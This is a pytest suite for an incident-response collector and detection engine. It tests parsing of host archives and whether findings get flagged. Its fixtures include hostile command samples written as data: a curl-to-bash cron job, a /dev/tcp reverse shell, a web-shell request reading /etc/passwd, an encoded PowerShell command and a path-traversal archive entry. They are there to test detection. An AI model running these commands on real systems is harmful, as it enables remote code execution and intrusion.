"""The collector scripts, and that the platform can use what they write."""
import io
import json
import os
import shutil
import subprocess
import sys
import tarfile
from pathlib import Path

import pytest

from app.collector import CollectorManager
from app.confidence_tiers import assign_tiers
from app.detection_engine import DetectionEngine

SCRIPTS = Path(__file__).resolve().parents[2] / "collectors"


def read(path) -> dict:
    return CollectorManager()._process_upload_sync(Path(path))["data"]


def findings(data) -> list[dict]:
    result = DetectionEngine().analyze(data)["findings"]
    assign_tiers(result, data)
    return result


def titles(data) -> dict:
    return {f["title"]: f for f in findings(data)}


# ── The scripts ──

def test_powershell_collector_is_plain_ascii():
    """Windows PowerShell 5.1 reads it in the local code page: one long dash
    in a string and the script does not start."""
    (SCRIPTS / "ir_collect.ps1").read_bytes().decode("ascii")


def test_shell_collector_needs_no_python():
    text = (SCRIPTS / "ir_collect.sh").read_text()
    code = "\n".join(l for l in text.splitlines() if not l.lstrip().startswith("#"))
    assert "python3 " not in code and text.startswith("#!/bin/sh")


@pytest.mark.skipif(sys.platform == "win32" or not shutil.which("sh"), reason="needs sh")
def test_shell_collector_from_start_to_finding(tmp_path):
    odd = tmp_path / 'we"ird na\\me'
    odd.mkdir()
    run = subprocess.run(["sh", str(SCRIPTS / "ir_collect.sh"), "--quick", "-o", str(odd)],
                         capture_output=True, text=True, timeout=300)
    assert run.returncode == 0, run.stdout + run.stderr
    [archive] = odd.iterdir()           # nothing but the archive is left behind
    assert archive.stat().st_mode & 0o077 == 0
    data = read(archive)
    assert data["system_info"][0]["hostname"]
    own = [p for p in data["processes"] if "ir_collect.sh" in p["cmdline"]]
    assert own and own[0]["path"].startswith("/") and own[0]["sha256"]
    assert any(u["name"] == "root" for u in data["users"])


@pytest.mark.skipif(sys.platform == "win32", reason="needs sh")
def test_shell_collector_refuses_a_missing_folder(tmp_path):
    run = subprocess.run(["sh", str(SCRIPTS / "ir_collect.sh"), "-o", str(tmp_path / "no")], capture_output=True)
    assert run.returncode == 2


@pytest.mark.skipif(not os.environ.get("IR_COLLECTIONS"), reason="only in CI, with archives of real computers")
def test_archives_of_real_computers():
    archives = [p for p in Path(os.environ["IR_COLLECTIONS"]).rglob("IR_*") if p.is_file()]
    assert archives
    for archive in archives:
        data = read(archive)
        assert "error" not in data, archive
        info = data["system_info"][0]
        limits = {l["artifact"]: l["reason"] for l in data.get("_parse_limits", [])}
        print(archive.name, info, {k: len(v) for k, v in data.items() if isinstance(v, list)}, limits, sep="\n")
        for f in findings(data):
            print(f["severity"], f["artifact"], f["title"], f["description"][:160], sep=" | ")
        assert len(data["processes"]) > 5 and data["installed_software"], archive
        quick = "copied_artifacts" not in data
        # The short run is the one with Loki-RS.
        assert ("loki_matches" in data) == quick, archive
        assert quick or len(data["audit_trail"]) > 10_000
        if info["os"] == "Windows":
            assert len(data["services"]) > 50 and data["scheduled_tasks"] and data["autoruns"]
            assert all(len(data[k]) > 0 for k in ("evtx_System", "evtx_Security", "firewall_rules", "loaded_modules"))
            assert quick or all(len(data[k]) > 0 for k in ("registry_SYSTEM", "shimcache", "amcache"))
            assert any(p["sha256"] and p["signed_by"] for p in data["processes"])
        else:
            assert any(p["sha256"] for p in data["processes"])
            assert data["launch_items" if info["os"] == "Darwin" else "systemd_units"]


# ── The archive ──

def make_archive(path, files: dict) -> Path:
    with tarfile.open(path, "w:gz") as tf:
        for name, value in files.items():
            body = value if isinstance(value, bytes) else json.dumps(value).encode()
            member = tarfile.TarInfo(f"IR_host/{name}")
            member.size = len(body)
            tf.addfile(member, io.BytesIO(body))
    return path


def test_what_was_not_collected_is_in_the_coverage(tmp_path):
    data = read(make_archive(tmp_path / "a.tar.gz", {
        "users.json": [{"name": "root", "uid": "0"}],
        "collection_log.json": [{"artifact": "auth_log", "status": "error", "reason": "needs root"}]}))
    coverage = DetectionEngine().analyze(data)["coverage"]
    assert "collection_log" not in data and not coverage["complete"]
    assert coverage["not_scanned"] == [{"artifact": "auth_log", "reason": "collector: needs root"}]


def test_copied_file_gets_its_own_name_back():
    data = {"collected_files_manifest": [{"stored_as": "ab.bin", "original_path": "/tmp/x"}],
            "yara_matches": [{"rule": "r", "filename": "IR/files/ab.bin", "_source_file": "IR/files/ab.bin"}]}
    CollectorManager._read_collection_log(data)
    assert data["yara_matches"][0]["filename"] == "/tmp/x"


def test_broken_archive_is_an_error(tmp_path):
    (tmp_path / "a.tar.gz").write_bytes(b"not an archive")
    assert "could not be read" in read(tmp_path / "a.tar.gz")["error"]


# ── Linux and macOS detection ──

LINUX = {"system_info": [{"hostname": "h", "os": "Linux"}]}


@pytest.mark.parametrize("artifact, row, title", [
    ("cron_jobs", {"path": "/etc/cron.d/x", "command": "* * * * * root curl -s http://203.0.113.9/a | bash"},
     "Cron job: Downloaded script run directly"),
    ("systemd_units", {"name": "a.service", "path": "/etc/systemd/system/a.service", "command": "/tmp/.x/k"},
     "systemd unit starts a program from a temporary folder"),
    ("launch_items", {"name": "a", "path": "/Library/LaunchDaemons/a.plist", "signed_by": "unsigned",
                      "program": "/Users/a/b", "command": "/Users/a/b -x"}, "macOS launch item starts an unsigned program"),
    ("shell_profiles", {"path": "/etc/ld.so.preload", "command": "/lib/x.so"},
     "Library loaded into every program (ld.so.preload)"),
    ("shell_history", {"user": "a", "path": "/home/a/.bash_history", "command": "bash -i >& /dev/tcp/203.0.113.9/443 0>&1"},
     "Command history: Reverse shell"),
    ("processes", {"pid": "2", "name": "k", "path": "/tmp/k (deleted)", "cmdline": "k"},
     "Program running from a temporary folder"),
    ("processes", {"pid": "2", "name": "k", "path": "/usr/bin/k", "cmdline": "[kworker/0:1]"},
     "Program pretends to be a kernel thread"),
    ("users", {"name": "svc", "uid": "0", "shell": "/bin/sh"}, "Second account with full (root) rights"),
    ("suid_files", {"path": "/usr/bin/bash", "mode": "-rwsr-xr-x"}, "SUID program that gives away its owner's rights"),
    ("changed_system_files", {"path": "/usr/sbin/sshd", "flags": "??5??????"}, "System program differs from its package"),
    ("wmi_subscriptions", {"name": "u", "command": "cmd /c a.exe"}, "WMI subscription runs a command"),
    ("protection_state", {"name": "Defender ExclusionPath", "value": "C:\\"},
     "Defender does not check a whole folder or file type"),
])
def test_attacks_are_found(artifact, row, title):
    assert title in titles({**LINUX, artifact: [row]})


@pytest.mark.parametrize("artifact, row", [
    ("shell_history", {"user": "a", "command": "curl http://localhost:8080/api | python3 -m json.tool"}),
    ("shell_history", {"user": "a", "command": "wget https://example.com/a.tar.gz && arp -a"}),
    ("suid_files", {"path": "/usr/bin/chsh", "mode": "-rwsr-xr-x"}),
    ("processes", {"pid": "2", "name": "kworker", "path": "", "cmdline": ""}),
    ("processes", {"pid": "2", "name": "a", "path": "/usr/bin/wget", "cmdline": "wget http://example.com"}),
    ("cron_jobs", {"path": "/etc/cron.daily/logrotate", "command": "/usr/sbin/logrotate /etc/logrotate.conf"}),
    ("recently_modified_files", {"path": "/home/a/mimikatz-notes.txt", "mode": "-rw-r--r--"}),
    ("wmi_subscriptions", {"name": "SCM Event Log Consumer", "command": "x"}),
])
def test_ordinary_things_are_left_alone(artifact, row):
    assert findings({**LINUX, artifact: [row]}) == []


def test_one_odd_file_name_does_not_hide_the_others():
    rows = [{"path": p, "mode": "-rwxr-xr-x"} for p in ("/tmp/a\\b", "/tmp/C:\\x", "/tmp/evil")]
    [hit] = findings({**LINUX, "recently_modified_files": rows})
    assert hit["title"] == "Program file in a temporary folder" and hit["occurrences"] == 3


def test_login_after_password_guessing():
    """Results of the text log parsers used to be thrown away."""
    failed = "2026-12-30T10:00:00+01:00 h sshd[1]: Failed password for root from 203.0.113.9 port 1 ssh2"
    login = failed.replace("Failed", "Accepted")
    found = titles({**LINUX, "auth_log": [{"raw": failed}] * 12 + [{"raw": login}]})
    hit = found["SSH login after many failed attempts"]
    assert hit["severity"] == "critical" and hit["evidence"]["timestamp"] == "2026-12-30T09:00:00Z"
    assert found["SSH password guessing from 203.0.113.9"]["evidence"]["attempt_count"] == 12
    # One typing mistake is not an attack.
    assert [f["severity"] for f in findings({**LINUX, "auth_log": [{"raw": failed}, {"raw": login}]})] == ["low", "low"]


def test_web_log_reports_what_was_answered_not_every_404():
    line = '203.0.113.9 - - [30/Dec/2026:10:00:00 +0000] "GET {} HTTP/1.1" {} 1'
    rows = [{"raw": line.format("/nothing", 404)}] * 50 + [{"raw": line.format("/shell.php?c=/etc/passwd", 200)}]
    assert [f["title"] for f in findings({**LINUX, "web_access_log": rows})] == ["Suspicious web request was answered"]


def test_report_names_the_examined_computer():
    from app.orchestrator import Orchestrator
    assert Orchestrator._hosts(LINUX) == ["h"] and Orchestrator._hosts({}) == []


# ── Original files of the disk ──

def chrome_history(path):
    import sqlite3
    con = sqlite3.connect(path)
    con.executescript("""
        CREATE TABLE urls (id INTEGER, url TEXT, title TEXT, visit_count INTEGER);
        CREATE TABLE visits (url INTEGER, visit_time INTEGER);
        CREATE TABLE downloads (id INTEGER, start_time INTEGER, target_path TEXT, total_bytes INTEGER, referrer TEXT);
        CREATE TABLE downloads_url_chains (id INTEGER, chain_index INTEGER, url TEXT);
        INSERT INTO urls VALUES (1, 'https://example.com/a', 'A', 2);
        INSERT INTO visits VALUES (1, 13300000000000000);
        INSERT INTO downloads VALUES (1, 13300000000000000, 'C:\\Users\\ana\\Downloads\\faktura.pdf.exe', 5, '');
        INSERT INTO downloads_url_chains VALUES (1, 0, 'http://203.0.113.9/f');""")
    con.commit()
    con.close()
    return path.read_bytes()


@pytest.mark.parametrize("place", ["disk/C/Users/ana/AppData/Local/Google/Chrome/User Data/Default/History",
                                   "disk/home/ana/.config/google-chrome/Default/History",
                                   "uploads/auto/C%3A/Users/ana/AppData/Local/Google/Chrome/User Data/Default/History"])
def test_browser_history_and_downloads(tmp_path, place):
    data = read(make_archive(tmp_path / "a.tar.gz", {place: chrome_history(tmp_path / "db")}))
    assert data["browser_history"] == [{"user": "ana", "browser": "Chrome", "timestamp": "2022-06-18T04:26:40+00:00",
                                        "url": "https://example.com/a", "title": "A", "visit_count": 2}]
    assert titles(data)["Downloaded program disguised as a document"]["severity"] == "high"


def test_unreadable_original_files_are_reported(tmp_path):
    data = read(make_archive(tmp_path / "a.tar.gz", {
        "disk/C/Windows/Prefetch/A.EXE-11111111.pf": b"broken", "disk/C/Users/ana/Desktop/a.lnk": b"broken",
        "disk/home/ana/.mozilla/firefox/x/places.sqlite": b"broken"}))
    reasons = {l["artifact"]: l["reason"] for l in data["_parse_limits"]}
    assert "1 of 1 files" in reasons["prefetch"] and "1 shortcut" in reasons["lnk"] and "places.sqlite" in reasons["browser_history"]


def test_archive_cannot_write_outside_its_folder(tmp_path):
    data = read(make_archive(tmp_path / "a.tar.gz", {"disk/C/Users/x/../../../../evil.lnk": b"x"}))
    assert "lnk" not in data
    # Without YARA rules (CI) that is reported as well; nothing else may be.
    assert {l["artifact"] for l in data.get("_parse_limits", [])} <= {"yara"}


# ── Loki-RS ──

def loki_log(*events, end=True) -> bytes:
    rows = [{"event_type": "scan_start", "message": "Loki-RS scan started"}, *events]
    if end:
        rows.append({"event_type": "scan_end", "message": "Loki-RS scan finished."})
    return "\n".join(map(json.dumps, rows)).encode()


def loki_match(rule, score, level, **where):
    return {"event_type": "file_match" if "file_path" in where else "process_match", "level": level, "score": score, **where,
            "reasons": [{"message": rule, "score": score, "matched_strings": ["$a: 'x' @ 1"]}]}


def test_loki_results_become_findings(tmp_path):
    yara = "YARA match with rule Webshell_X"
    data = read(make_archive(tmp_path / "a.tar.gz", {"loki.jsonl": loki_log(
        loki_match(yara, 90, "ALERT", file_path="/var/www/a.php"),
        loki_match("YARA-X match with rule Mimikatz_X", 90, "ALERT", pid=7, process_name="bash"),
        loki_match("File Name IOC matched PATTERN: x", 90, "ALERT", file_path="/opt/x"))}))
    assert "loki" not in data and "_parse_limits" not in data
    found = titles(data)
    assert found["Loki-RS: Webshell_X"]["severity"] == "critical" and found["Loki-RS: Webshell_X"]["tier"] == "LIKELY"
    # Text in memory may only have been read there; a name proves nothing.
    assert found["Loki-RS: Mimikatz_X (in memory)"]["severity"] == "high"
    assert found["Loki-RS: File Name IOC matched"]["severity"] == "medium"


def test_loki_log_uploaded_alone_and_cut_short(tmp_path):
    (tmp_path / "loki.jsonl").write_bytes(loki_log({"event_type": "error", "level": "ERROR", "message": "no access"}, end=False))
    data = read(tmp_path / "loki.jsonl")
    assert data["loki_matches"] == []
    reasons = " ".join(l["reason"] for l in data["_parse_limits"])
    assert "no access" in reasons and "did not finish" in reasons


# ── The other new lists ──

@pytest.mark.parametrize("artifact, row, title", [
    ("archive_contents", {"archive": "/a.zip", "path": "x/faktura.pdf.exe"}, "Archive with a program disguised as a document"),
    ("shared_folders", {"name": "x", "path": "C:\\", "access": "Everyone: Allow Full"}, "Shared folder that anyone can write to"),
    ("shared_folders", {"name": "x", "options": "*(ro,no_root_squash)"}, "Shared folder gives remote root full rights"),
    ("firewall_rules", {"name": "x", "action": "Allow", "direction": "In", "enabled": True, "program": "C:\\Users\\Public\\a.exe"},
     "Firewall lets others reach a program in an unusual folder"),
    ("loaded_modules", {"path": "C:\\Users\\Public\\a.dll", "signed_by": "unsigned", "processes": "a (1)"},
     "Unsigned library loaded from an unusual folder"),
    ("srum_network", {"path": "\\Device\\HarddiskVolume3\\Users\\Public\\r.exe", "bytes_sent": 9e9},
     "Large upload by a program in an unusual folder"),
    ("pca_launches", {"path": "C:\\Users\\Public\\a.exe", "last_run": "x"}, "Program started from Public"),
    ("jump_lists", {"target": "powershell.exe", "args": "-enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA"}, "Suspicious LNK target: PowerShell encoded command"),
])
def test_new_lists_are_examined(artifact, row, title):
    found = titles({artifact: [row]})
    assert any(t.startswith(title) for t in found), list(found)


@pytest.mark.parametrize("artifact, row", [
    ("shared_folders", {"name": "C$", "path": "C:\\", "access": "BUILTIN\\Administrators: Allow Full"}),
    ("firewall_rules", {"name": "x", "action": "Allow", "direction": "In", "enabled": False, "program": "C:\\ProgramData\\Acme\\server.exe"}),
    ("loaded_modules", {"path": "C:\\ProgramData\\A\\a.dll", "signed_by": "Adobe Inc."}),
    ("browser_downloads", {"url": "https://example.com/a.exe", "path": "C:\\Users\\a\\Downloads\\a.exe"}),
    ("personal_files", {"path": "/home/a/.ssh/id_rsa", "kind": "ssh private key"}),
    ("systemd_units", {"name": "x", "path": "/usr/lib/systemd/system/x", "command": "/usr/sbin/xfs_scrub -b -M /tmp/scrub/ %f"}),
    ("syslog_recent", {"raw": "2026-12-30T13:49:39Z h systemd[1]: modprobe@dm_multipath.service: Deactivated successfully."}),
])
def test_ordinary_new_things_are_left_alone(artifact, row):
    assert findings({artifact: [row]}) == []


def test_addresses_known_from_earlier_attacks(tmp_path, monkeypatch):
    (tmp_path / "iocs").mkdir()
    (tmp_path / "iocs" / "c2-iocs.txt").write_text("# APT X\nevil.example\n10.0.0.1\n198.51.100.7\n")
    monkeypatch.setenv("YARA_RULES_DIR", str(tmp_path))
    found = titles({"browser_history": [{"url": "https://a.evil.example/x"}, {"url": "https://notevil.example/"}],
                    "network_connections": [{"remote": "198.51.100.7:443", "process_name": "a"}, {"remote": "10.0.0.1:443", "process_name": "a"}]})
    assert {t for t in found if "known from" in t} == {f"Address known from earlier attacks: {a}" for a in ("evil.example", "198.51.100.7")}


def test_inventory_of_the_computer_is_in_the_report():
    from app.html_report import _render_inventory
    from app.inventory import build_inventory
    from app.row_store import MemoryRowSource
    tables = build_inventory(MemoryRowSource({
        "processes": [{"pid": "1", "name": "<b>", "cmdline": "x"}] * 1001, "users": [{"name": "root", "uid": "0"}]}))
    assert [t["title"] for t in tables] == ["Processes", "Local accounts"] and tables[0]["columns"] == ["PID", "Name", "Command"]
    out = _render_inventory(tables)
    assert "1001 (the first 1000 are shown)" in out and "<b>" not in out.replace("<summary><b>", "") and _render_inventory([]) == ""


@pytest.mark.skipif(sys.platform == "win32", reason="needs sh")
def test_print_config_collects_nothing(tmp_path):
    run = subprocess.run(["sh", str(SCRIPTS / "ir_collect.sh"), "--print-config", "-o", str(tmp_path)], capture_output=True, text=True)
    assert run.returncode == 0 and "copied_artifacts" in run.stdout and not list(tmp_path.iterdir())
